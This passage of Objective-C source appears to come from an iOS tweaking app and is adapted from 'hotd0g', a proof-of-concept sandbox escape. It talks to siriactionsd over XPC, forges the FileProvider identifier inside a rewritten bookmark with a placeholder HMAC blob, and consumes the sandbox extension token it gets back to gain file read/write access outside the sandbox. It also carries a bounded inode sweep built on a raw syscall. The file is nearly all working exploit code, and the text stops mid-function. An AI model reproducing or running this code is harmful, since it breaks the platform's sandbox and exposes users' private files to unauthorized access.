// SPDX-License-Identifier: GPL-3.0-only
//
//  GXHotd0gAccess.m
//
//  Adapted from hotd0g - a sandbox escape for iOS 15.0 to 27.3 (RC),
//  Copyright (C) 2026 Simon Münch (lostfnm), GPL-3.0.
//  https://github.com/lostfnm/hotd0g
//
//  Only the reversible read/write primitive is kept: connect to
//  com.apple.siri.VoiceShortcuts.xpc, forge the FileProvider item identifier inside a
//  carrier bookmark, let siriactionsd resolve it, consume the scope token. The PoC's
//  inode sweep is kept in a bounded form because the LocalStorage `fid=` route needs an
//  inode for targets the sandbox refuses to lstat.

#import "GXHotd0gAccess.h"
#import "GXProbeShim.h"

#import <TargetConditionals.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <stdatomic.h>
#import <dirent.h>
#import <dlfcn.h>
#import <errno.h>
#import <stdio.h>
#import <string.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <xpc/xpc.h>
#import <dlfcn.h>
#import <sys/syscall.h>

NSString *const GXAccessRouteDefaultsKey = @"GestaltEdit.access.route.v2";

#pragma mark - logging

static void GXHLog(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void GXHLog(NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:arguments];
    va_end(arguments);
    NSLog(@"[splork] %@", line);
    {
        NSString *documents = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *path = [documents stringByAppendingPathComponent:@"gestaltedit-access.log"];
        NSString *payload = [[@"[splork] " stringByAppendingString:line] stringByAppendingString:@"\n"];
        NSFileHandle *handle = [NSFileHandle fileHandleForWritingAtPath:path];
        if (handle) { [handle seekToEndOfFile]; [handle writeData:[payload dataUsingEncoding:NSUTF8StringEncoding]]; [handle closeFile]; }
        else { [payload writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:nil]; }
    }
    [[NSNotificationCenter defaultCenter] postNotificationName:@"GestaltEdit.access.log"
                                                       object:nil
                                                     userInfo:@{@"message": [@"[splork] " stringByAppendingString:line]}];
}

#pragma mark - daemon interface

@class FPSandboxingURLWrapper;

@protocol GXVoiceShortcutManager
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
// 27.x replies with (wrapper, replyBookmark, error); older builds use (wrapper, error).
// Which one is in force is read from the daemon's own protocol at connect time.
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

/// The same call as the macOS-era/26.x builds declare it, without the reply bookmark.
@protocol GXVoiceShortcutManagerLegacy
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
@end

static id gConnection;
static id gProxy;
static NSInteger gConnectionState;   // 0 unknown, 1 ready, 2 failed
static NSString *gConnectionError;
static NSInteger gCompletionArity = 3;
static NSInteger gStrategyInUse = -1;
static NSInteger gArityOverride;
static NSString *gMethodTypes;
static atomic_bool gInterrupted;
static NSDate *gNextRetry;
static BOOL gRealProtocol;

static NSLock *GXHDLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSMutableDictionary<NSString *, id> *gLastGrant;

static NSString *GXHDNormalizedPath(NSString *path) {
    if (![path isKindOfClass:NSString.class] || !path.length) return @"";
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : path;
}

/// Reads the block arity out of the daemon protocol's completion argument encoding.
static NSInteger GXHDCompletionArity(Protocol *protocol) {
    if (!protocol) return 3;
    struct objc_method_description description =
        protocol_getMethodDescription(protocol, @selector(resolveBookmarkData:completion:), YES, YES);
    const char *block = description.types ? strstr(description.types, "@?<") : NULL;
    if (!block) return 3;
    block += 3;
    if (*block == 'v') block++;
    NSInteger objects = 0;
    for (; *block && *block != '>'; block++) {
        if (*block == '@') objects++;
    }
    // The first '@' pair describes the block itself, the rest are its parameters.
    NSInteger arity = objects - 1;
    return (arity == 2 || arity == 3) ? arity : 3;
}

static int64_t (*GXHDConsume)(const char *);
static int (*GXHDRelease)(int64_t);

static void GXHDLoadSandbox(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        GXHDConsume = (int64_t (*)(const char *))dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        GXHDRelease = (int (*)(int64_t))dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    });
}

static int64_t GXHDConsumeToken(NSData *token) {
    if (!token.length) return -1;
    GXHDLoadSandbox();
    if (!GXHDConsume) return -1;
    NSMutableData *text = [token mutableCopy];
    char terminator = 0;
    [text appendBytes:&terminator length:1];
    return GXHDConsume(text.bytes);
}

#pragma mark - bookmark records

static uint32_t GXHDRead32(NSData *data, NSUInteger offset, BOOL *ok) {
    if (offset + 4 > data.length) { *ok = NO; return 0; }
    uint32_t value = 0;
    [data getBytes:&value range:NSMakeRange(offset, 4)];
    return OSSwapLittleToHostInt32(value);
}

static uint32_t GXHDKeyOffset(NSData *bookmark, NSUInteger header, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOffset = GXHDRead32(bookmark, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger table = header + tocOffset;
        uint32_t next = GXHDRead32(bookmark, table + 12, &ok);
        uint32_t count = GXHDRead32(bookmark, table + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = table + 20 + i * 12;
            uint32_t found = GXHDRead32(bookmark, entry, &ok);
            uint32_t offset = GXHDRead32(bookmark, entry + 4, &ok);
            if (!ok) break;
            if (found == key) return offset;
        }
        tocOffset = next;
    }
    return UINT32_MAX;
}

static NSData *GXHDRecordFor(NSData *bookmark, uint32_t key) {
    BOOL ok = YES;
    uint32_t header = GXHDRead32(bookmark, 12, &ok);
    if (!ok || bookmark.length < 16) return nil;
    uint32_t offset = GXHDKeyOffset(bookmark, header, key);
    if (offset == UINT32_MAX) return nil;
    NSUInteger base = header + offset;
    uint32_t length = GXHDRead32(bookmark, base, &ok);
    uint32_t type = GXHDRead32(bookmark, base + 4, &ok);
    if (!ok || base + 8 + length > bookmark.length) return nil;
    (void)type;
    return [bookmark subdataWithRange:NSMakeRange(base + 8, length)];
}

static uint32_t GXHDAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t length) {
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    uint32_t offset = (uint32_t)body.length;
    uint32_t swappedLength = OSSwapHostToLittleInt32(length);
    uint32_t swappedType = OSSwapHostToLittleInt32(type);
    [body appendBytes:&swappedLength length:4];
    [body appendBytes:&swappedType length:4];
    if (length) [body appendBytes:data length:length];
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    return offset;
}

static uint32_t GXHDEmit(NSData *source, NSUInteger header, uint32_t oldOffset,
                         NSMutableData *body, NSMutableDictionary *memo,
                         uint32_t leafOffset, NSData *replacement,
                         uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    if (oldOffset == leafOffset && replacement) {
        return GXHDAppend(body, leafType, replacement.bytes, (uint32_t)replacement.length);
    }
    NSNumber *seen = memo[@(oldOffset)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = header + oldOffset;
    uint32_t length = GXHDRead32(source, base, &ok);
    uint32_t type = GXHDRead32(source, base + 4, &ok);
    if (!ok || base + 8 + length > source.length) { *bad = YES; return 0; }

    uint32_t newOffset;
    if (type == 0x0601) {
        NSMutableArray<NSNumber *> *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= length; i += 4) {
            uint32_t child = GXHDRead32(source, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(GXHDEmit(source, header, child, body, memo, leafOffset, replacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offsets = [NSMutableData data];
        for (NSNumber *child in children) {
            uint32_t value = OSSwapHostToLittleInt32(child.unsignedIntValue);
            [offsets appendBytes:&value length:4];
        }
        newOffset = GXHDAppend(body, 0x0601, offsets.bytes, (uint32_t)offsets.length);
    } else {
        newOffset = GXHDAppend(body, type, (const uint8_t *)source.bytes + base + 8, length);
    }
    memo[@(oldOffset)] = @(newOffset);
    return newOffset;
}

/// Replaces (or adds) one TOC key of a bookmark, preserving header and TOC chain.
static NSData *GXHDRewriteKey(NSData *source, uint32_t key, NSData *record, NSString **error) {
    BOOL ok = YES;
    uint32_t header = GXHDRead32(source, 12, &ok);
    if (!ok || header < 16 || header > source.length) {
        if (error) *error = @"bad bookmark header";
        return nil;
    }
    uint32_t targetOffset = GXHDKeyOffset(source, header, key);

    NSMutableArray<NSNumber *> *identifiers = [NSMutableArray array];
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *tables = [NSMutableArray array];
    uint32_t tocOffset = GXHDRead32(source, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger table = header + tocOffset;
        uint32_t identifier = GXHDRead32(source, table + 8, &ok);
        uint32_t next = GXHDRead32(source, table + 12, &ok);
        uint32_t count = GXHDRead32(source, table + 16, &ok);
        if (!ok || count > 256) {
            if (error) *error = @"bad bookmark TOC";
            return nil;
        }
        NSMutableArray<NSArray<NSNumber *> *> *entries = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = table + 20 + i * 12;
            uint32_t found = GXHDRead32(source, entry, &ok);
            uint32_t offset = GXHDRead32(source, entry + 4, &ok);
            if (!ok) {
                if (error) *error = @"bad bookmark TOC entry";
                return nil;
            }
            [entries addObject:@[@(found), @(offset)]];
        }
        [identifiers addObject:@(identifier)];
        [tables addObject:entries];
        tocOffset = next;
    }
    if (!tables.count) {
        if (error) *error = @"bookmark has no TOC";
        return nil;
    }
    if (targetOffset == UINT32_MAX && record) {
        NSMutableArray<NSArray<NSNumber *> *> *primary = tables.firstObject;
        if (primary.count >= 256) {
            if (error) *error = @"primary TOC full";
            return nil;
        }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *rewritten = [NSMutableArray array];
    for (NSMutableArray<NSArray<NSNumber *> *> *entries in tables) {
        NSMutableArray<NSArray<NSNumber *> *> *updated = [NSMutableArray array];
        for (NSArray<NSNumber *> *pair in entries) {
            uint32_t found = pair[0].unsignedIntValue;
            uint32_t offset = pair[1].unsignedIntValue;
            uint32_t fresh = GXHDEmit(source, header, offset, body, memo,
                                      record ? targetOffset : UINT32_MAX, record, 0x0101, &bad);
            if (bad) {
                if (error) *error = @"bookmark record walk failed";
                return nil;
            }
            [updated addObject:@[@(found), @(fresh)]];
        }
        [rewritten addObject:updated];
    }

    NSMutableArray<NSNumber *> *tableOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < rewritten.count; i++) {
        while (body.length % 4) { uint8_t pad = 0; [body appendBytes:&pad length:1]; }
        [tableOffsets addObject:@(body.length)];
        NSMutableArray<NSArray<NSNumber *> *> *entries = rewritten[i];
        uint32_t count = (uint32_t)entries.count;
        uint32_t size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe;
        uint32_t identifier = identifiers[i].unsignedIntValue;
        uint32_t next = 0;
        uint32_t value = OSSwapHostToLittleInt32(size);      [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(magic);              [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(identifier);         [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(next);               [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(count);              [body appendBytes:&value length:4];
        for (NSArray<NSNumber *> *pair in entries) {
            uint32_t found = OSSwapHostToLittleInt32(pair[0].unsignedIntValue);
            uint32_t offset = OSSwapHostToLittleInt32(pair[1].unsignedIntValue);
            uint32_t reserved = 0;
            [body appendBytes:&found length:4];
            [body appendBytes:&offset length:4];
            [body appendBytes:&reserved length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tableOffsets.count; i++) {
        uint32_t next = OSSwapHostToLittleInt32(tableOffsets[i + 1].unsignedIntValue);
        [body replaceBytesInRange:NSMakeRange(tableOffsets[i].unsignedIntValue + 12, 4) withBytes:&next length:4];
    }
    uint32_t first = OSSwapHostToLittleInt32(tableOffsets.firstObject.unsignedIntValue);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&first length:4];

    NSMutableData *output = [NSMutableData dataWithBytes:source.bytes length:header];
    [output appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)output.length);
    [output replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return output;
}

#pragma mark - xpc plumbing

static void GXHDInvalidateLocked(NSString *reason) {
    if (reason) gConnectionError = reason;
    gProxy = nil;
    gConnection = nil;
    gConnectionState = 2;
}

/// Asks the system what this process is allowed to do, instead of guessing from the
/// daemon's reaction: VCAccessSpecifier is the exact object siriactionsd builds from the
/// peer's audit token before accepting a connection.
static NSString *GXHDClientPrivileges(void) {
    dlopen("/System/Library/PrivateFrameworks/VoiceShortcutClient.framework/VoiceShortcutClient", RTLD_NOW);
    Class specifier = NSClassFromString(@"VCAccessSpecifier");
    if (!specifier) return @"VCAccessSpecifier unavailable";
    id spec = nil;
    @try {
        spec = ((id (*)(id, SEL))objc_msgSend)((id)specifier, @selector(accessSpecifierForCurrentProcess));
    } @catch (NSException *exception) {
        return [NSString stringWithFormat:@"specifier threw: %@", exception.reason ?: @"?"];
    }
    if (!spec) return @"no specifier for this process";
    BOOL allowConnection = NO;
    BOOL allowBookmarks = NO;
    @try {
        allowConnection = ((BOOL (*)(id, SEL))objc_msgSend)(spec, @selector(allowConnection));
        allowBookmarks = ((BOOL (*)(id, SEL))objc_msgSend)(spec, @selector(allowFileBookmarksAccess));
    } @catch (NSException *exception) {
        return [NSString stringWithFormat:@"specifier query threw: %@", exception.reason ?: @"?"];
    }
    return [NSString stringWithFormat:@"allowConnection=%d allowFileBookmarksAccess=%d spec=%@",
            allowConnection, allowBookmarks, [spec description]];
}

static NSString *GXHDShortcutsInstalled(void) {
    dlopen("/System/Library/Frameworks/MobileCoreServices.framework/MobileCoreServices", RTLD_NOW);
    Class proxyClass = NSClassFromString(@"LSApplicationProxy");
    if (!proxyClass) return @"LSApplicationProxy unavailable";
    id proxy = ((id (*)(id, SEL, id))objc_msgSend)((id)proxyClass,
        @selector(applicationProxyForIdentifier:), @"com.apple.shortcuts");
    if (!proxy) return @"com.apple.shortcuts not found";
    id installed = ((id (*)(id, SEL))objc_msgSend)(proxy, @selector(isInstalled));
    return [NSString stringWithFormat:@"com.apple.shortcuts installed=%@", installed ?: @"?"];
}

static NSString *const GXHDBuildTag = @"12g";

static NSString *gProbeText;
static BOOL gServiceReachable;

/// Is the daemon actually alive? A missing spawn and a crash look identical from XPC,
/// so the process table is the tiebreaker.
static BOOL GXHDProcessRunning(const char *wanted) {
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t size = 0;
    if (sysctl(mib, 4, NULL, &size, NULL, 0) != 0 || size == 0) {
        GXHLog(@"process probe unavailable: errno=%d (%s)", errno, strerror(errno));
        return NO;
    }
    char *buffer = malloc(size);
    if (!buffer) return NO;
    // kinfo_proc is not in the public SDK headers, so walk the raw records:
    // offsetof(struct kinfo_proc, kp_proc) keeps the prefix layout (p_comm is the
    // second field, right after p_forw/p_back/p_list le_next/le_prev pointers).
    BOOL found = NO;
    if (sysctl(mib, 4, buffer, &size, NULL, 0) == 0) {
        const size_t recordSize = sizeof(struct kinfo_proc);
        const size_t nameOffset = offsetof(struct kinfo_proc, kp_proc) + 4 * sizeof(void *);
        size_t count = size / recordSize;
        for (size_t i = 0; i < count && !found; i++) {
            const char *name = buffer + i * recordSize + nameOffset;
            if (nameOffset + 16 > recordSize) break;
            if (!strncmp(name, wanted, 16)) found = YES;
        }
    }
    free(buffer);
    return found;
}

/// One raw XPC round trip. No NSXPC layer, no reply block: if this is also killed, the
/// daemon is rejecting the client itself, not the method or the signature.
static NSString *GXHDRawPing(NSString *service) {
    __block NSString *result = @"timeout";
    // The SDK marks xpc_connection_create_mach_service unavailable on iOS, so it is
    // resolved at runtime exactly like GXProbeShim does.
    typedef xpc_connection_t (*GXHDCreateService)(const char *, dispatch_queue_t, uint64_t);
    GXHDCreateService create = (GXHDCreateService)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!create) return @"xpc create unavailable";
    xpc_connection_t connection = create(service.UTF8String, NULL, 0);
    if (!connection) return @"create failed";
    xpc_connection_set_event_handler(connection, ^(xpc_object_t event) {
        if (xpc_get_type(event) == XPC_TYPE_ERROR) {
            const char *description = xpc_dictionary_get_string(event, XPC_ERROR_KEY_DESCRIPTION);
            result = [NSString stringWithFormat:@"connection error: %s", description ?: "?"];
        }
    });
    xpc_connection_activate(connection);
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    xpc_object_t message = xpc_dictionary_create_empty();
    xpc_connection_send_message_with_reply(connection, message, dispatch_get_global_queue(0, 0), ^(xpc_object_t reply) {
        if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
            const char *description = xpc_dictionary_get_string(reply, XPC_ERROR_KEY_DESCRIPTION);
            result = [NSString stringWithFormat:@"reply error: %s", description ?: "?"];
        } else {
            char *text = xpc_copy_description(reply);
            result = [NSString stringWithFormat:@"reply: %s", text ?: "?"];
            free(text);
        }
        dispatch_semaphore_signal(semaphore);
    });
    dispatch_semaphore_wait(semaphore, dispatch_time(DISPATCH_TIME_NOW, 3 * NSEC_PER_SEC));
    xpc_connection_cancel(connection);
    return result;
}



/// One connection attempt. Strategy picks the interface source and the connection
/// options: 0/2 use the daemon's protocol, 1/3 the local declaration; odd indexes add
/// NSXPCConnectionPrivileged (0x1000). The daemon can close a connection before the
/// first message if it dislikes one of the two, so both are tried before giving up.
static BOOL GXHDConnectStrategyLocked(NSInteger strategy) {
    if (gConnectionState == 1 && gProxy && gConnection && gStrategyInUse == strategy) return YES;
    if (gConnection) { [gConnection invalidate]; gConnection = nil; gProxy = nil; }
    gConnectionState = 0;

    static dispatch_once_t loadOnce;
    dispatch_once(&loadOnce, ^{
        const char *frameworks[] = {
            "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
            "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
            "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
            "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
            "/System/Library/Frameworks/FileProvider.framework/FileProvider",
        };
        for (size_t i = 0; i < sizeof(frameworks) / sizeof(frameworks[0]); i++) dlopen(frameworks[i], RTLD_NOW);
    });

    Class connectionClass = NSClassFromString(@"NSXPCConnection");
    if (!connectionClass) { GXHDInvalidateLocked(@"NSXPCConnection unavailable"); return NO; }

    static dispatch_once_t markerOnce;
    dispatch_once(&markerOnce, ^{ GXHLog(@"backend %@", GXHDBuildTag); });

    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    gRealProtocol = real != nil;
    gCompletionArity = GXHDCompletionArity(real);
    if (real) {
        struct objc_method_description description =
            protocol_getMethodDescription(real, @selector(resolveBookmarkData:completion:), YES, YES);
        gMethodTypes = description.types ? @(description.types) : nil;
    }
    // strategy bit 0: local declaration instead of the daemon protocol
    // strategy bit 1: NSXPCConnectionPrivileged
    // strategy bit 2: reply block with the legacy two arguments
    BOOL useRealInterface = ((strategy & 1) == 0) && real != nil;
    NSXPCInterface *interface = useRealInterface
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(GXVoiceShortcutManager)];

    gArityOverride = (strategy & 4) ? 2 : 3;
    NSUInteger options = (strategy & 2) ? 0x1000 : 0;
    SEL initializer = NSSelectorFromString(@"initWithMachServiceName:options:");
    id (*create)(id, SEL, NSString *, NSUInteger) =
        (id (*)(id, SEL, NSString *, NSUInteger))[connectionClass instanceMethodForSelector:initializer];
    NSXPCConnection *connection = create([connectionClass alloc], initializer,
                                         @"com.apple.siri.VoiceShortcuts.xpc", options);
    if (!connection) { GXHDInvalidateLocked(@"could not create NSXPCConnection"); return NO; }

    [connection setRemoteObjectInterface:interface];
    __weak NSXPCConnection *weakConnection = connection;
    [connection setInterruptionHandler:^{
        atomic_store(&gInterrupted, true);
        GXHLog(@"strategy %ld: interrupted", (long)strategy);
        NSLock *lock = GXHDLock();
        [lock lock];
        if (gConnection == weakConnection) {
            gProxy = nil;
            gConnection = nil;
            gConnectionError = [NSString stringWithFormat:@"interrupted (strategy %ld)", (long)strategy];
        }
        [lock unlock];
    }];
    [connection setInvalidationHandler:^{
        atomic_store(&gInterrupted, true);
        GXHLog(@"strategy %ld: invalidated", (long)strategy);
    }];
    [connection resume];

    gConnection = connection;
    gProxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        GXHLog(@"strategy %ld proxy error: %@ %ld %@", (long)strategy, error.domain,
               (long)error.code, error.localizedDescription ?: @"");
    }];
    gConnectionState = 1;
    gStrategyInUse = strategy;
    GXHLog(@"connection up: strategy=%ld options=0x%lx realInterface=%d arity=%ld (parsed %ld)",
           (long)strategy, (unsigned long)options, useRealInterface,
           (long)gArityOverride, (long)gCompletionArity);
    return YES;
}

/// One synchronous resolve. Returns YES when a scope token came back.
static BOOL GXHDResolveLocked(NSData *bookmark, NSString **outURL, NSData **outScope,
                              NSString **outError, NSTimeInterval timeout) {
    if (!gProxy) {
        if (outError) *outError = @"no proxy";
        return NO;
    }
    __block NSString *url = nil;
    __block NSString *failure = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);

    void (^capture)(id) = ^(id wrapper) {
        if (!wrapper) return;
        @try {
            scope = [wrapper valueForKey:@"scope"];
            url = [[wrapper valueForKey:@"url"] path];
        } @catch (NSException *exception) {
            failure = [NSString stringWithFormat:@"KVC on wrapper: %@", exception.reason ?: @"?"];
        }
    };

    void (^finish)(NSError *) = ^(NSError *error) {
        if (error) failure = [NSString stringWithFormat:@"%@ %ld %@", error.domain, (long)error.code,
                              error.localizedDescription ?: @""];
        dispatch_semaphore_signal(semaphore);
    };

    NSInteger arity = gArityOverride ?: gCompletionArity;
    @try {
        if (arity == 2) {
            id<GXVoiceShortcutManagerLegacy> legacy = gProxy;
            [legacy resolveBookmarkData:bookmark completion:^(FPSandboxingURLWrapper *wrapper, NSError *error) {
                capture(wrapper);
                finish(error);
            }];
        } else {
            id<GXVoiceShortcutManager> current = gProxy;
            [current resolveBookmarkData:bookmark completion:^(FPSandboxingURLWrapper *wrapper, NSData *reply, NSError *error) {
                (void)reply;
                capture(wrapper);
                finish(error);
            }];
        }
    } @catch (NSException *exception) {
        if (outError) *outError = [NSString stringWithFormat:@"invoke failed: %@", exception.reason ?: @"?"];
        return NO;
    }

    if (dispatch_semaphore_wait(semaphore, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outError) *outError = [NSString stringWithFormat:@"no reply within %.1fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outError) *outError = failure;
    return scope.length > 0;
}

static NSString *GXHDTokenClass(NSData *token) {
    NSString *text = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!text) {
        NSMutableString *printable = [NSMutableString string];
        const unsigned char *bytes = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++) {
            [printable appendFormat:@"%c", (bytes[i] >= 0x20 && bytes[i] < 0x7f) ? bytes[i] : '.'];
        }
        text = printable;
    }
    if ([text containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([text containsString:@"com.apple.app-sandbox.read"]) return @"read";
    if ([text containsString:@"com.apple.security.exception"]) return @"exception";
    return @"unknown";
}

#pragma mark - carrier bookmark

static NSArray<NSDictionary *> *gCarrierCandidates;
static NSInteger gCarrierState;   // 0 untried, 1 ready, 2 failed

/// Placeholder for the HMAC prefix hotd0g proves the resolving path never validates.
static NSString *const GXHDSyntheticBlob = @"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";

/// Every anchor the app can bookmark, in preference order. The first candidate that
/// resolves wins, so a reachable iCloud Drive bookmark is used exactly like upstream
/// hotd0g does while the app's own container keeps the route App Group independent.
static BOOL GXHDCarriersLocked(void) {
    if (gCarrierState == 1 && gCarrierCandidates.count) return YES;
    if (gCarrierState == 2) return NO;

    NSMutableArray<NSString *> *anchors = [NSMutableArray array];
    NSString *cloud = @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
    if (access(cloud.fileSystemRepresentation, F_OK) == 0) [anchors addObject:cloud];
    [anchors addObject:NSHomeDirectory()];
    [anchors addObject:[NSHomeDirectory() stringByAppendingPathComponent:@"Documents"]];
    NSString *caches = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Caches"];
    if (access(caches.fileSystemRepresentation, F_OK) == 0) [anchors addObject:caches];

    NSMutableArray<NSDictionary *> *candidates = [NSMutableArray array];

    // blobswap's step: bookmark Mobile Documents, let the daemon resolve it, consume the
    // scope, and only then bookmark com~apple~CloudDocs. The CloudDocs bookmark carries a
    // real FileProvider identifier; a synthetic blob resolves to EPERM, which is exactly
    // what a forged identifier fails with when the blob was never valid.
    NSString *documents = @"/private/var/mobile/Library/Mobile Documents";
    NSString *cloudPath = [documents stringByAppendingPathComponent:@"com~apple~CloudDocs"];
    NSError *bootstrapError = nil;
    NSData *bootstrap = [[NSURL fileURLWithPath:documents] bookmarkDataWithOptions:0
                                                includingResourceValuesForKeys:nil
                                                                 relativeToURL:nil
                                                                         error:&bootstrapError];
    if (bootstrap.length && gProxy) {
        NSString *url = nil, *failure = nil;
        NSData *scope = nil;
        if (GXHDResolveLocked(bootstrap, &url, &scope, &failure, 6)) {
            int64_t handle = GXHDConsumeToken(scope);
            GXHLog(@"bootstrap %@ -> %@ handle=%lld", documents, url ?: @"?", (long long)handle);
        } else {
            GXHLog(@"bootstrap resolve failed: %@", failure ?: @"no scope");
        }
    } else {
        GXHLog(@"bootstrap bookmark unavailable: %@", bootstrapError.localizedDescription ?: @"missing");
    }
    NSData *cloudBookmark = [[NSURL fileURLWithPath:cloudPath] bookmarkDataWithOptions:0
                                                includingResourceValuesForKeys:nil
                                                                 relativeToURL:nil
                                                                         error:NULL];
    if (cloudBookmark.length) {
        NSData *record = GXHDRecordFor(cloudBookmark, 0x2070);
        NSArray<NSString *> *parts = record.length
            ? [[[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding] componentsSeparatedByString:@"/"]
            : nil;
        if (parts.count >= 2 && parts[1].length) {
            [candidates addObject:@{@"anchor": cloudPath, @"bookmark": cloudBookmark, @"blob": parts[1],
                                    @"realBlob": @YES}];
            GXHLog(@"carrier candidate: %@ bookmark=%luB blob=real", cloudPath,
                   (unsigned long)cloudBookmark.length);
        }
    }

    for (NSString *anchor in anchors) {
        NSError *error = nil;
        NSData *bookmark = [[NSURL fileURLWithPath:anchor] bookmarkDataWithOptions:0
                                                includingResourceValuesForKeys:nil
                                                                 relativeToURL:nil
                                                                         error:&error];
        if (!bookmark.length) continue;
        NSString *blob = GXHDSyntheticBlob;
        NSData *record = GXHDRecordFor(bookmark, 0x2070);
        if (record.length) {
            NSString *identifier = [[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding];
            NSArray<NSString *> *parts = [identifier componentsSeparatedByString:@"/"];
            if (parts.count >= 2 && parts[1].length) blob = parts[1];
        }
        [candidates addObject:@{@"anchor": anchor, @"bookmark": bookmark, @"blob": blob,
                                @"realBlob": @(record.length > 0)}];
        GXHLog(@"carrier candidate: %@ bookmark=%luB blob=%@", anchor, (unsigned long)bookmark.length,
               record.length ? @"real" : @"synthetic");
    }
    gCarrierCandidates = candidates;
    gCarrierState = candidates.count ? 1 : 2;
    if (!candidates.count) GXHLog(@"carrier: no usable anchor bookmark");
    return gCarrierState == 1;
}

#pragma mark - inode lookup for the LocalStorage route

static NSMutableDictionary<NSString *, NSNumber *> *gInodeMap;
static NSMutableDictionary<NSString *, NSNumber *> *gInodeMisses;
static NSTimeInterval gLastSweep;

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

static long GXHDFsGetPath(char *buffer, size_t length, fsid_t fsid, uint64_t object) {
    return syscall(SYS_fsgetpath, buffer, length, &fsid, object);
}

static NSNumber *GXHDInodeForPath(NSString *path) {
    struct stat info;
    if (lstat(path.fileSystemRepresentation, &info) == 0) return @(info.st_ino);

    if (!gInodeMap) gInodeMap = [NSMutableDictionary dictionary];
    if (!gInodeMisses) gInodeMisses = [NSMutableDictionary dictionary];
    if (gInodeMap[path]) return gInodeMap[path];
    if (gInodeMisses[path]) return nil;
    // One sweep per minute is enough while callers probe several unknown paths.
    if (gLastSweep && [NSDate timeIntervalSinceReferenceDate] - gLastSweep < 60) return nil;

    struct statfs volume;
    if (statfs("/private/var", &volume)) return nil;

    NSString *probe = [NSTemporaryDirectory() stringByAppendingPathComponent:NSUUID.UUID.UUIDString];
    int descriptor = open(probe.fileSystemRepresentation, O_CREAT | O_EXCL | O_WRONLY | O_NOFOLLOW | O_CLOEXEC, 0600);
    struct stat own;
    uint64_t upper = 0;
    if (descriptor >= 0) {
